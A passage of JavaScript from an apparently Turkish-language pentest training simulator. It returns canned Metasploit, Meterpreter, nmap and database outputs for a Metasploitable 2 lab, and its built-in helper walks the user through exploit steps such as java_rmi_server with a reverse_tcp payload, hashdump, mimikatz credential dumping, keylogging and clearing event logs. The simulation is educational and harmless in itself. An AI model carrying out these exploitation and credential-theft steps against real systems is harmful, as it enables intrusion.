                return `<span style="color:#34d399;">[*] Using configured payload ${esc(state.msfPayload)}</span>`;
            }
            if (lower === 'show payloads') {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Compatible Payloads (${esc(state.msfFullModule || 'exploit/multi/misc/java_rmi_server')}):
   #  Name                          Disclosure Date  Rank    Description
   -  ----                          ---------------  ----    -----------
   0  java/meterpreter/reverse_tcp  .                normal  Java Meterpreter, Java Reverse TCP Stager
   1  java/meterpreter/bind_tcp     .                normal  Java Meterpreter, Java Bind TCP Stager (WSL2 / NAT Uyumlu)</pre>`;
            }
            if (lower === 'show options' || lower === 'options') {
                const modTitle = state.msfFullModule || 'exploit/multi/misc/java_rmi_server';
                const isEternal = modTitle.includes('eternalblue') || modTitle.includes('ms17_010');
                const payTitle = state.msfPayload || (isEternal ? 'windows/x64/meterpreter/reverse_tcp' : 'java/meterpreter/reverse_tcp');
                const isBind = payTitle.includes('bind_tcp');
                const payRows = isBind
                    ? `   LPORT    ${esc(state.msfLport.padEnd(15, ' '))} yes       The listen port\n   RHOST    ${esc(state.msfRhost.padEnd(15, ' '))} no        The target address`
                    : `   LHOST    ${esc(state.msfLhost.padEnd(15, ' '))} yes       The listen address (an interface may be specified)\n   LPORT    ${esc(state.msfLport.padEnd(15, ' '))} yes       The listen port`;
                const modRows = isEternal
                    ? `   RHOSTS   ${esc(state.msfRhost.padEnd(15, ' '))} yes       The target host(s), see https://docs.metasploit.com/\n   RPORT    ${esc((state.msfRport || '445').padEnd(15, ' '))} yes       The target port (TCP)\n   SMBDomain .               no        (Optional) The Windows domain to use for authentication`
                    : `   HTTPDELAY 10              no        Time that the HTTP Server will wait for the payload request\n   RHOSTS   ${esc(state.msfRhost.padEnd(15, ' '))} yes       The target host(s), see https://docs.metasploit.com/\n   RPORT    ${esc((state.msfRport || '1099').padEnd(15, ' '))} yes       The target port (TCP)\n   SRVHOST  0.0.0.0          yes       The local host or network interface to listen on\n   SRVPORT  8080             yes       The local port to listen on`;
                const targetName = isEternal ? 'Automatic Target (Windows 7 / Server 2008 R2 / 2012 x64)' : 'Generic (Java Payload)';
                return `<pre style="color:#e2e8f0;font-size:11.5px;line-height:1.45;">
Module options (${esc(modTitle)}):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
${modRows}


Payload options (${esc(payTitle)}):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
${payRows}


Exploit target:

   Id  Name
   --  ----
   0   ${targetName}
</pre>`;
            }
            if (lower.startsWith('set ')) {
                const parts = cmd.trim().split(/\s+/);
                const key = (parts[1] || '').toUpperCase();
                const val = parts.slice(2).join(' ');
                if (!val) return `<span style="color:#f87171;">[-] Kullanım: set &lt;PARAMETRE&gt; &lt;DEĞER&gt;</span>`;
                if (key === 'RHOSTS' || key === 'RHOST') {
                    state.msfRhost = val;
                    return `<span style="color:#34d399;">${key} =&gt; ${esc(val)}</span>`;
                }
                if (key === 'LHOST') {
                    state.msfLhost = val;
                    return `<span style="color:#34d399;">LHOST =&gt; ${esc(val)}</span>`;
                }
                if (key === 'LPORT') {
                    state.msfLport = val;
                    return `<span style="color:#34d399;">LPORT =&gt; ${esc(val)}</span>`;
                }
                if (key === 'RPORT') {
                    state.msfRport = val;
                    return `<span style="color:#34d399;">RPORT =&gt; ${esc(val)}</span>`;
                }
                if (key === 'PAYLOAD') {
                    state.msfPayload = val;
                    return `<span style="color:#34d399;">PAYLOAD =&gt; ${esc(val)}</span>`;
                }
                return `<span style="color:#34d399;">${esc(key)} =&gt; ${esc(val)}</span>`;
            }
            if (lower === 'sessions' || lower === 'sessions -l') {
                if (!state.msfSessionOpen) return `<span style="color:#94a3b8;">No active sessions.</span>`;
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Active sessions
===============
  Id  Name  Type                   Information                         Connection
  --  ----  ----                   -----------                         ----------
  1         meterpreter java/linux root @ metasploitable.localdomain   ${esc(state.msfLhost)}:${esc(state.msfLport)} -&gt; ${esc(state.msfRhost)}:${rand(49152,61000)}</pre>`;
            }
            if (lower.startsWith('sessions -i')) {
                if (!state.msfSessionOpen) return `<span style="color:#f87171;">[-] Invalid session identifier: 1</span>`;
                state.mode = 'meterpreter';
                updatePromptUI();
                return `<span style="color:#34d399;">[*] Starting interaction with 1...</span>`;
            }
            if (lower === 'exploit' || lower === 'run' || lower.startsWith('exploit ')) {
                const pay = state.msfPayload || 'java/meterpreter/reverse_tcp';
                const isBind = pay.includes('bind_tcp');
                const isShellOnly = pay.startsWith('cmd/unix');
                const rhost = state.msfRhost || '10.10.1.5';
                const rport = state.msfRport || '1099';
                const lhost = state.msfLhost || '192.168.1.105';
                const lport = state.msfLport || '4444';
                const ephPort = rand(49152, 62000);
                state.msfSessionOpen = true;
                state.mode = isShellOnly ? 'msf_shell' : 'meterpreter';
                updatePromptUI();

                const handlerLine = isBind
                    ? `[*] Started bind TCP handler against ${esc(rhost)}:${esc(lport)}`
                    : `[*] Started reverse TCP handler on ${esc(lhost)}:${esc(lport)}`;
                const connTuple = isBind
                    ? `${esc(lhost)}:${ephPort} -&gt; ${esc(rhost)}:${esc(lport)}`
                    : `${esc(lhost)}:${esc(lport)} -&gt; ${esc(rhost)}:${ephPort}`;
                const sessLine = isShellOnly
                    ? `[*] Command shell session 1 opened (${connTuple}) at ${nowFull()}`
                    : `[*] Meterpreter session 1 opened (${connTuple}) at ${nowFull()}`;
                const tipLine = isShellOnly
                    ? `[İpucu] Standart Command Shell açıldı! 'whoami', 'id', 'uname -a' veya çıkmak için 'exit' yazabilirsiniz.`
                    : `[İpucu] Meterpreter oturumu açıldı! 'sysinfo', 'getuid', 'ps', 'ifconfig' veya Linux kabuğu için 'shell' yazabilirsiniz.`;

                return `<pre style="color:#7dd3fc;font-size:12px;line-height:1.5;">${handlerLine}
[*] ${esc(rhost)}:${esc(rport)} - Sending exploit stage (${esc(state.msfModule || 'java_rmi_server')})...
[*] Sending stage (58053 bytes) to ${esc(rhost)}
<span style="color:#34d399;font-weight:800;">${sessLine}</span>
<span style="color:#fde047;">${tipLine}</span></pre>`;
            }
            return `<span style="color:#f87171;">[-] Unknown command: ${esc(cmd)}. 'help', 'show options' veya 'exit' yazın.</span>`;
        }

        if (state.mode === 'meterpreter') {
            if (lower === 'help' || lower === '?') {
                return `<pre style="color:#e2e8f0;font-size:12px;">
<span style="color:#34d399;font-weight:800;">Meterpreter Oturum Komutları (Post-Exploitation Lab):</span>
  sysinfo            Hedef makinenin işletim sistemi, çekirdek ve mimari bilgisini çeker
  getuid / getpid    Aktif kullanıcı yetkisini ve süreç (PID) numarasını gösterir
  getsystem          Token Impersonation / Named Pipe ile SYSTEM yetkisi alır
  hashdump           Yerel SAM / NTLM parola hash'lerini döker (Pass-the-Hash)
  migrate &lt;pid&gt;      Oturumu başka bir sürece (ör: migrate 3912) gizlice taşır
  ps                 Aktif süreçleri (PID/User/Path) listeler
  ifconfig / ipaddr  Hedef makinenin ağ arayüzlerini listeler
  run autoroute      İç ağa (10.10.2.0/24) pivoting rotası ekler
  portfwd add        Uzak iç portu yerel makineye tüneller
  screenshot         Hedef masaüstünden anlık görüntü yakalar (Lab)
  clearev            Olay günlüklerini temizler (Blue Team: Event ID 1102!)
  shell              Doğrudan etkileşimli sistem terminaline düşer
  background         Oturumu arka plana alıp msf6 konsoluna döner
  exit               Meterpreter oturumunu kapatır</pre>`;
            }
            if (lower === 'getsystem') {
                return `<pre style="color:#34d399;font-size:11.5px;">...got system via technique 1 (Named Pipe Impersonation (In Memory/Admin)).
<span style="color:#fde047;">[+] NT AUTHORITY\\SYSTEM yetkisi alındı!</span></pre>`;
            }
            if (lower === 'hashdump') {
                return `<pre style="color:#fbbf24;font-size:11.5px;">Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
svc_backup:1001:aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c:::
<span style="color:#7dd3fc;">[*] İpucu: Kırmak için 'hashcat -m 1000' veya Pass-the-Hash için 'crackmapexec' kullanın.</span></pre>`;
            }
            if (lower.startsWith('migrate')) {
                const pid = cmd.split(/\s+/)[1] || '3912';
                return `<pre style="color:#34d399;font-size:11.5px;">[*] Migrating from 4782 to ${esc(pid)}...
[+] Migration completed successfully! (Oturum artık PID ${esc(pid)} içinde gizli.)</pre>`;
            }
            if (lower.includes('autoroute') || lower.startsWith('route ')) {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">[*] Adding a route to 10.10.2.0/255.255.255.0 via Session 1...
<span style="color:#34d399;">[+] Route added to subnet 10.10.2.0/255.255.255.0 from host's routing table (Pivoting aktif!).</span></pre>`;
            }
            if (lower.startsWith('portfwd')) {
                return `<pre style="color:#34d399;font-size:11.5px;">[*] Local TCP relay created: 127.0.0.1:3389 &lt;-&gt; 10.10.2.10:3389</pre>`;
            }
            if (lower === 'screenshot') {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">[*] Screenshot saved to: /home/kali/lfl_cap_${rand(1000,9999)}.jpeg (1920x1080)</pre>`;
            }
            if (lower === 'clearev') {
                return `<pre style="color:#fca5a5;font-size:11.5px;">[*] Wiping 142 records from Application...
[*] Wiping 89 records from System...
[*] Wiping 312 records from Security...
<span style="color:#fbbf24;">[!] Blue Team Notu: Güvenlik logunu silmek Windows'ta Event ID 1102 (Audit Log Cleared) alarmı üretir!</span></pre>`;
            }
            if (lower === 'load kiwi') {
                return `<pre style="color:#34d399;font-size:11.5px;">Loading extension kiwi...
  .#####.   mimikatz 2.2.0 20191125 (x64/windows)
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \\ ##  /*** Benjamin DELPY \`gentilkiwi\` ***/
<span style="color:#fde047;">[+] Kiwi (Mimikatz) modülü belleğe yüklendi! 'creds_all' veya 'lsa_dump_sam' çalıştırabilirsiniz.</span></pre>`;
            }
            if (lower === 'creds_all' || lower === 'lsa_dump_sam') {
                return `<pre style="color:#fbbf24;font-size:11.5px;">[+] Running as SYSTEM — Dumping LSASS &amp; Kerberos credentials:
wdigest / kerberos Credentials
==============================
Username    Domain     Password / NTLM
--------    ------     ---------------
burak_wyxz  LFL.CORP   CyberLab2026!
svc_sql     LFL.CORP   8846f7eaee8fb117ad06bdd830b7586c</pre>`;
            }
            if (lower === 'keyscan_start') return `<span style="color:#34d399;">Starting the keystroke sniffer...</span>`;
            if (lower === 'keyscan_stop') return `<span style="color:#fbbf24;">Stopping the keystroke sniffer...</span>`;
            if (lower === 'keyscan_dump') {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Dumping captured keystrokes...
admin@lfl.corp&lt;Tab&gt;Winter2026!&lt;CR&gt;</pre>`;
            }
            if (lower.includes('local_exploit_suggester')) {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">[*] 10.10.1.5 - Collecting local exploits for x86/linux...
[+] 10.10.1.5 - exploit/linux/local/udev_netlink: The target appears to be vulnerable.
[+] 10.10.1.5 - exploit/linux/local/dirty_cow: The target appears to be vulnerable.</pre>`;
            }
            if (lower.startsWith('download ')) {
                const f = cmd.split(/\s+/)[1] || 'lab_flag.txt';
                return `<span style="color:#34d399;">[*] Downloading: ${esc(f)} -&gt; /home/kali/${esc(f)} (100% done)</span>`;
            }
            if (lower.startsWith('upload ')) {
                const f = cmd.split(/\s+/)[1] || 'linpeas.sh';
                return `<span style="color:#34d399;">[*] Uploading: /home/kali/${esc(f)} -&gt; /tmp/${esc(f)} (100% done)</span>`;
            }
            if (lower === 'arp' || lower === 'netstat') {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">Active Connections / ARP Neighbors (${esc(state.msfRhost)}):
  10.10.1.1     00:50:56:c0:00:08   Gateway
  10.10.2.10    00:0c:29:aa:bb:cc   Internal-DC01 (Pivoting Hedefi!)</pre>`;
            }
            if (lower === 'sysinfo') {
                return `<pre style="color:#a7f3d0;font-size:12px;line-height:1.45;">Computer        : metasploitable.localdomain
OS              : Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 (i386)
Architecture    : x86
System Language : en_US
Meterpreter     : java/linux</pre>`;
            }
            if (lower === 'getuid') return `<span style="color:#34d399;">Server username: root</span>`;
            if (lower === 'getpid') return `<span style="color:#7dd3fc;">Current pid: 4782</span>`;
            if (lower === 'pwd') return `<span style="color:#e2e8f0;">/root</span>`;
            if (lower === 'ls' || lower === 'dir') {
                return `<pre style="color:#e2e8f0;font-size:11.5px;">Listing: /root
==============
Mode              Size  Type  Last modified              Name
----              ----  ----  -------------              ----
100600/rw-------  412   fil   2026-11-20 14:10:00 +0300  .bash_history
040755/rwxr-xr-x  4096  dir   2026-11-20 14:12:00 +0300  .ssh
100644/rw-r--r--  98    fil   2026-11-20 14:15:00 +0300  lab_flag.txt</pre>`;
            }
            if (lower.startsWith('cat ')) {
                if (lower.includes('flag')) return `<span style="color:#fde047;font-weight:800;">LFL{metasploitable2_java_rmi_1099_meterpreter_master}</span>`;
                if (lower.includes('passwd')) return `<pre style="color:#a7f3d0;font-size:11.5px;">root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/bin/sh\nmsfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash\npostgres:x:108:117:PostgreSQL administrator,,,:/var/lib/postgresql:/bin/bash</pre>`;
                return `<span style="color:#94a3b8;">[*] Dosya okundu (${esc(cmd.slice(4))}).</span>`;
            }
            if (lower === 'ps') {
                return `<pre style="color:#7dd3fc;font-size:11.5px;">Process List (Metasploitable 2)
===============================
 PID   PPID  Name              Arch  User      Path
 ---   ----  ----              ----  ----      ----
 1     0     init              x86   root      /sbin/init
 3844  1     vsftpd            x86   root      /usr/sbin/vsftpd
 3912  1     sshd              x86   root      /usr/sbin/sshd
 4120  1     mysqld            x86   mysql     /usr/sbin/mysqld
 4288  1     apache2           x86   www-data  /usr/sbin/apache2
 4415  1     smbd              x86   root      /usr/sbin/smbd
 4690  1     rmiregistry       x86   root      /usr/bin/grmiregistry
 4782  4690  java              x86   root      /usr/lib/jvm/java-6-sun/bin/java</pre>`;
            }
            if (lower === 'ifconfig' || lower === 'ipconfig' || lower === 'ipaddr') {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">Interface  2
============
Name         : eth0
Hardware MAC : 00:0c:29:4f:8e:12
MTU          : 1500
IPv4 Address : ${esc(state.msfRhost)}
IPv4 Netmask : 255.255.255.0</pre>`;
            }
            if (lower === 'background' || lower === 'bg') {
                state.mode = 'msf';
                updatePromptUI();
                return `<span style="color:#fbbf24;">[*] Backgrounding session 1...</span>`;
            }
            if (lower === 'shell') {
                state.mode = 'msf_shell';
                updatePromptUI();
                return `<pre style="color:#34d399;font-size:12px;">Process ${rand(4810, 5390)} created.
Channel 1 created.
<span style="color:#94a3b8;">[Metasploitable 2 Linux Kabuğu Aktif — Meterpreter'a dönmek için 'exit' yazın]</span></pre>`;
            }
            return `<span style="color:#f87171;">[-] Unknown Meterpreter command: ${esc(cmd)}. 'help', 'sysinfo' veya 'shell' deneyin.</span>`;
        }

        if (state.mode === 'msf_shell') {
            if (lower === 'whoami') return `<span style="color:#34d399;">root</span>`;
            if (lower === 'id') return `<span style="color:#a7f3d0;">uid=0(root) gid=0(root) groups=0(root)</span>`;
            if (lower === 'hostname') return `<span style="color:#e2e8f0;">metasploitable</span>`;
            if (lower.startsWith('uname')) return `<span style="color:#7dd3fc;">Linux metasploitable 2.6.24-16-server #1 SMP Thu Apr 10 13:58:00 UTC 2008 i686 GNU/Linux</span>`;
            if (lower === 'pwd') return `<span style="color:#e2e8f0;">/root</span>`;
            if (lower.startsWith('ls')) return `<pre style="color:#e2e8f0;font-size:11.5px;">total 16\ndrwx------  4 root root 4096 Nov 20 14:15 .\ndrwxr-xr-x 21 root root 4096 Apr 10  2008 ..\n-rw-r--r--  1 root root   98 Nov 20 14:15 lab_flag.txt\ndrwxr-xr-x  2 root root 4096 Nov 20 14:12 .ssh</pre>`;
            if (lower === 'ip a' || lower === 'ifconfig') {
                return `<pre style="color:#a7f3d0;font-size:11.5px;">eth0      Link encap:Ethernet  HWaddr 00:0c:29:4f:8e:12
          inet addr:${esc(state.msfRhost)}  Bcast:${esc(state.msfRhost.replace(/\.\d+$/, '.255'))}  Mask:255.255.255.0
          UP BROADCAST RUNNING MULTICAST  MTU:1500  Metric:1</pre>`;
            }
            if (lower === 'cat /etc/issue') return `<span style="color:#fde047;">Ubuntu 8.04 \\n \\l (Metasploitable 2 Vulnerable Lab VM)</span>`;
            if (lower.includes('lab_flag.txt')) return `<span style="color:#fde047;font-weight:800;">LFL{metasploitable2_java_rmi_1099_meterpreter_master}</span>`;
            if (lower === 'cat /etc/passwd') return `<pre style="color:#a7f3d0;font-size:11.5px;">root:x:0:0:root:/root:/bin/bash\nmsfadmin:x:1000:1000:msfadmin,,,:/home/msfadmin:/bin/bash\nservice:x:1002:1002:,,,:/home/service:/bin/bash</pre>`;
            return `<span style="color:#94a3b8;">root@metasploitable:/# ${esc(cmd)} -> tamamlandı ('whoami', 'id', 'uname -a', 'ls -la', 'exit' deneyin)</span>`;
        }

        if (state.mode === 'mysql') {
            if (lower.includes('show databases')) {
                return `<pre style="color:#a7f3d0;font-size:12px;">+--------------------+\n| Database           |\n+--------------------+\n| information_schema |\n| prod_app_db     |\n| users_vault        |\n+--------------------+\n3 rows in set (0.0${rand(1,4)} sec)</pre>`;
            }
            if (lower.includes('show tables')) {
                return `<pre style="color:#a7f3d0;font-size:12px;">+--------------------------+\n| Tables_in_prod_app_db |\n+--------------------------+\n| audit_logs               |\n| operators                |\n| api_tokens               |\n+--------------------------+</pre>`;
            }
            if (lower.includes('select')) {
                return `<pre style="color:#7dd3fc;font-size:12px;">+----+------------+-----------+---------------------+\n| id | username   | role      | last_login          |\n+----+------------+-----------+---------------------+\n|  1 | burak_wyxz | ADMIN     | ${nowFull()} |\n|  2 | sunny_sec  | OPERATOR  | ${nowFull()} |\n+----+------------+-----------+---------------------+</pre>`;
            }
            return `<span style="color:#94a3b8;">Query OK, ${rand(0,3)} rows affected (0.0${rand(1,5)} sec). ('SHOW TABLES;', 'SELECT * FROM operators;', 'exit')</span>`;
        }

        if (state.mode === 'python') {
            const printM = cmd.match(/^print\s*\((.*)\)$/i);
            if (printM) {
                try {
                    const expr = printM[1].trim();
                    if (/^['"][^'"]*['"]$/.test(expr)) return esc(expr.slice(1, -1));
                    if (/^[0-9+\-*/().\s]+$/.test(expr)) return String(Function('"use strict";return (' + expr + ')')());
                } catch (e) {}
                return esc(printM[1]);
            }
            if (/^[0-9+\-*/().\s]+$/.test(cmd)) {
                try { return String(Function('"use strict";return (' + cmd + ')')()); } catch (e) {}
            }
            return `<span style="color:#a7f3d0;">&gt;&gt; [Python 3.12 Sandbox] İfade işlendi (${nowTime()}). Çıkmak için exit() yazın.</span>`;
        }

        if (state.mode === 'redis') {
            if (lower === 'ping') return `<span style="color:#34d399;">PONG</span>`;
            if (lower.startsWith('keys')) return `<pre style="color:#7dd3fc;">1) "session:admin:burak"\n2) "rate_limit:10.10.1.5"\n3) "ctf:flag:cache"</pre>`;
            if (lower === 'info') return `<pre style="color:#e2e8f0;">redis_version:7.2.4\nuptime_in_seconds:${rand(1400, 99999)}\nconnected_clients:${rand(2, 14)}</pre>`;
            return `<span style="color:#94a3b8;">(nil) — 'PING', 'KEYS *', 'INFO' veya 'exit' yazın.</span>`;
        }

        return null;
    }

    function generateDynamicOutput(rawCmd, foundCmd) {
        const trimmed = rawCmd.trim();
        const lower = trimmed.toLowerCase();
        const clean = lower.replace(/^sudo\s+/, '').replace(/^powershell\s+/, '').replace(/^\.\//, '').trim();
        const tokens = trimmed.replace(/^sudo\s+/i, '').split(/\s+/);
        const bin = (clean.split(/\s+/)[0] || '');
        const t = nowTime();
        const full = nowFull();

        const vfsOut = handleVfsCommand(rawCmd);
        if (vfsOut !== null) return vfsOut;

        if (bin === 'bettercap') {
            state.mode = 'bettercap';
            updatePromptUI();
            return `<pre style="color:#e2e8f0;font-family:var(--font-mono);font-size:11.5px;line-height:1.45;">
<span style="color:#f43f5e;font-weight:800;"> _          _   _
| |__   ___| |_| |_ ___ _ __ ___ __ _ _ __
| '_ \\ / _ \\ __| __/ _ \\ '__/ __/ _\` | '_ \\
| |_) |  __/ |_| ||  __/ | | (_| (_| | |_) |
|_.__/ \\___|\\__|\\__\\___|_|  \\___\\__,_| .__/
                                     |_|   v2.32.0</span>
[${t}] [sys.log] [inf] bettercap started on interface <span style="color:#34d399;">eth0 (192.168.1.105)</span>
[${t}] [sys.log] [inf] Gateway: <span style="color:#38bdf8;">192.168.1.1</span> (${randMac()})
<span style="color:#fbbf24;">Type 'help' for available modules.</span></pre>`;
        }

        if (bin === 'msfconsole') {
            state.mode = 'msf';
            state.msfModule = null;
            state.msfFullModule = null;
            updatePromptUI();
            return `<pre style="color:#f87171;font-family:var(--font-mono);font-size:11.5px;line-height:1.4;">
  =[ <span style="color:#fde047;font-weight:800;">metasploit v6.4.12-dev</span>                          ]
+ -- --=[ 2420 exploits - 1245 auxiliary - 432 post       ]
+ -- --=[ 1468 payloads - 47 encoders - 11 nops           ]

<span style="color:#34d399;">msf6 &gt; type 'help', 'search java_rmi' or 'use exploit/multi/misc/java_rmi_server'</span></pre>`;
        }

        if (bin === 'mysql' || bin === 'psql' || bin === 'sqlite3') {
            state.mode = 'mysql';
            updatePromptUI();
            return `<pre style="color:#38bdf8;font-size:12px;">Welcome to the LFL SQL Monitor. Server version: 8.0.39-Ubuntu (${full})
Type 'SHOW TABLES;', 'SELECT * FROM operators;', or 'exit' to quit.</pre>`;
        }

        if ((bin === 'python3' || bin === 'python') && clean.split(/\s+/).length === 1) {
            state.mode = 'python';
            updatePromptUI();
            return `<span style="color:#fbbf24;">Python 3.12.3 (main, ${full}) on linux — 'print("merhaba")' veya 'exit()' yazın.</span>`;
        }

        if (bin === 'redis-cli') {
            state.mode = 'redis';
            updatePromptUI();
            return `<span style="color:#f87171;">Connected to Redis 127.0.0.1:6379 (${t}). 'PING', 'KEYS *', 'INFO' veya 'exit' yazın.</span>`;
        }

        if (bin === 'nmap') {
            const target = tokens.slice(1).find(x => !x.startsWith('-') && !/^\d+(,\d+)*$/.test(x)) || '10.10.1.5';
            if (tokens.includes('-sn')) {
                const netPrefix = target.replace(/\/\d+$/, '').replace(/\.\d+$/, '');
                return `<pre style="color:#7dd3fc;font-size:11.5px;line-height:1.45;">Starting Nmap 7.95 ( https://nmap.org ) at ${full} EEST
Nmap scan report for gateway.vmnet (${esc(netPrefix)}.1)
Host is up (0.00042s latency).
MAC Address: 00:50:56:c0:00:08 (VMware Virtual Switch)
Nmap scan report for metasploitable.localdomain (${esc(netPrefix)}.5)
Host is up (0.00084s latency).
MAC Address: 00:0C:29:4F:8E:12 (VMware Virtual NIC - Metasploitable 2)
Nmap scan report for Sunny-Kali (${esc(netPrefix)}.105)
Host is up.
Nmap done: 256 IP addresses (3 hosts up) scanned in 1.${rand(42,95)} seconds</pre>`;
            }
            const portArg = getFlag(tokens, '-p');
            const ports = portArg ? portArg.split(',').slice(0, 12) : ['21', '22', '53', '80', '443', '445', '1099', '3306', '6379', '8080'];
            const svcMap = {
                '21': 'ftp         vsftpd 2.3.4',
                '22': 'ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)',
                '23': 'telnet      Linux telnetd',
                '25': 'smtp        Postfix smtpd',
                '53': 'domain      ISC BIND 9.4.2',
                '80': 'http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)',
                '139': 'netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)',
                '443': 'ssl/http    nginx 1.24.0 (TLSv1.3 | CN=api.internal.corp)',
                '445': 'netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)',
                '1099': 'java-rmi    GNU Classpath grmiregistry',
                '1524': 'bindshell   Metasploitable root shell',
                '2121': 'ftp         ProFTPD 1.3.1',
                '3306': 'mysql       MySQL 5.0.51a-3ubuntu5',
                '5432': 'postgresql  PostgreSQL DB 8.3.0 - 8.3.7',
                '6379': 'redis       Redis key-value store 7.2.4',
                '8080': 'http        Apache Tomcat/Coyote JSP engine 1.1'
            };
            const has1099 = ports.map(p => p.trim()).includes('1099');
            const portLines = ports.map(p => {
                const portClean = p.trim();
                const svc = svcMap[portClean] || 'unknown     custom-service';
                return `${(portClean + '/tcp').padEnd(9, ' ')} <span style="color:#34d399;">open</span>  ${svc}`;
            }).join('\n');
            const discLines = ports.slice(0, 4).map(p => `Discovered open port ${esc(p.trim())}/tcp on ${esc(target)}`).join('\n');
            const rmiExtra = has1099
                ? `\n| rmi-dumpregistry:\n|   jmxrmi\n|     javax.management.remote.rmi.RMIServerImpl_Stub`
                : `\n|_http-server-header: Apache/2.2.8 (Ubuntu) DAV/2`;
            const isScriptScan = tokens.includes('-sC') || lower.includes('smb-vuln-ms17-010') || lower.includes('--script');
            const eternalExtra = isScriptScan
                ? `\n\nHost script results:\n| smb-vuln-ms17-010:\n|   <span style="color:#f87171;font-weight:800;">VULNERABLE:</span>\n|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)\n|     State: <span style="color:#f87171;font-weight:800;">VULNERABLE</span>\n|     IDs:  CVE:CVE-2017-0143\n|     Risk factor: HIGH\n|       A critical remote code execution vulnerability exists in Microsoft SMBv1\n|       servers (ms17-010 - EternalBlue).`
                : '';
            return `<pre style="color:#7dd3fc;font-size:11.5px;line-height:1.45;">Starting Nmap 7.95 ( https://nmap.org ) at ${full} EEST
NSE: Loaded 156 scripts for scanning.
Initiating SYN Stealth Scan against ${esc(target)}
${discLines}
Initiating Service scan (-sV) against ${esc(target)}
Nmap scan report for ${has1099 ? 'metasploitable.localdomain' : 'api.internal.corp'} (${esc(target)})
Host is up (0.00${rand(12, 68)}s latency).
${ports.length > 1 ? `Not shown: ${1000 - ports.length} closed tcp ports (reset)\n` : ''}PORT      STATE SERVICE     VERSION
${portLines}${rmiExtra}${eternalExtra}
MAC Address: 00:0C:29:4F:8E:12 (VMware Virtual NIC)
Service Info: OS: Linux (Metasploitable 2 Lab); CPE: cpe:/o:linux:linux_kernel:2.6.24

Nmap done: 1 IP address (1 host up) scanned in ${rand(1, 4)}.${rand(12, 88)} seconds</pre>`;
        }


        // === AUTHENTIC REAL-WORLD CLI ENGINES FOR ALL REMAINING 95 BINARIES ===

        // === LINUX CORE & SCRIPT RUNNERS & BETTERCAP ONE-LINERS ===
        if (bin === 'whoami') return `<span style="color:#e2e8f0;">kali</span>`;
        if (bin === 'ai') {
            const q = tokens.slice(1).join(' ').trim().toLowerCase();
            const last = (state.lastCmd || '').toLowerCase();
            const outP = (state.lastOutPlain || '').toLowerCase();
            let reply = '';

            if (!q || q.includes('son') || q.includes('acikla') || q.includes('açıkla') || q.includes('bu ne') || q.includes('siradaki') || q.includes('sıradaki')) {
                if (!last) {
                    reply = 'Henüz bir tarama veya komut çalıştırmadın. Önce <code>nmap</code>, <code>ffuf</code>, <code>sqlmap</code> veya <code>sudo bettercap</code> çalıştır; sonra bana <code>ai son çıktıyı açıkla</code> diye sor!';
                } else if (last.includes('1099') || outP.includes('java-rmi')) {
                    reply = 'Son <strong>Nmap</strong> taramasında hedefte <strong>Port 1099 (java-rmi / GNU Classpath grmiregistry)</strong> açık! Metasploitable 2 laboratuvarında doğrudan <strong>Meterpreter</strong> oturumu almak için:<br>1) <code>msfconsole</code><br>2) <code>use exploit/multi/misc/java_rmi_server</code><br>3) <code>set PAYLOAD java/meterpreter/reverse_tcp</code> (WSL2 arkasındaysan <code>bind_tcp</code>)<br>4) <code>set RHOSTS 10.10.1.5</code> &amp; <code>set LHOST 192.168.1.105</code><br>5) <code>exploit</code>';
                } else if (last.includes('nmap') || last.includes('masscan')) {
                    reply = 'Son <strong>Nmap</strong> taramasında hedefte <strong>21 (FTP)</strong>, <strong>22 (SSH)</strong>, <strong>80 (Web)</strong>, <strong>445 (Samba)</strong> ve <strong>1099 (Java RMI)</strong> açık görünüyor. Sıradaki adım:<br>1) Web dizinleri için: <code>ffuf -u http://10.10.1.5/FUZZ -mc 200</code><br>2) Meterpreter labı için: <code>msfconsole</code>';
                } else if (last.includes('ffuf') || last.includes('gobuster') || last.includes('nikto')) {
                    reply = 'Web taramasında <code>/admin</code>, <code>/api/v1</code> ve <code>backup.zip</code> gibi kritik yollar bulundu! Sıradaki adım: Parametrelerde SQL açığı aramak için <code>sqlmap -u http://10.10.1.5/item.php?id=1</code> çalıştırmak.';
                } else if (last.includes('sqlmap')) {
                    reply = 'Tebrikler! <strong>UNION tabanlı SQL Injection</strong> açığı yakalanmış ve <code>prod_app_db</code> veritabanı tespit edilmiş. Savunma (Blue Team) tarafında bunu kapatmak için Prepared Statements (Parametrik Sorgu) kullanılır.';
                } else if (last.includes('bettercap') || last.includes('responder') || last.includes('arpspoof') || outP.includes('ntlmv2')) {
                    reply = 'Ağda <strong>MITM / Kimlik Avı</strong> trafiği yakalanmış! Yakalanan parolaları veya NTLMv2 hash\'lerini kırmak için sıradaki adım: <code>hashcat</code> veya <code>john</code> kullanmaktır.';
                } else {
                    reply = `Son çalıştırdığın <code>${esc(state.lastCmd)}</code> komutu başarıyla tamamlandı. İleri keşif için <code>nmap</code>, web taraması için <code>ffuf</code> veya ağ dinleme için <code>sudo bettercap</code> deneyebilirsin.`;
                }
            } else if (q.includes('1099') || q.includes('rmi') || q.includes('meterpreter') || q.includes('metasploitable') || q.includes('wsl')) {
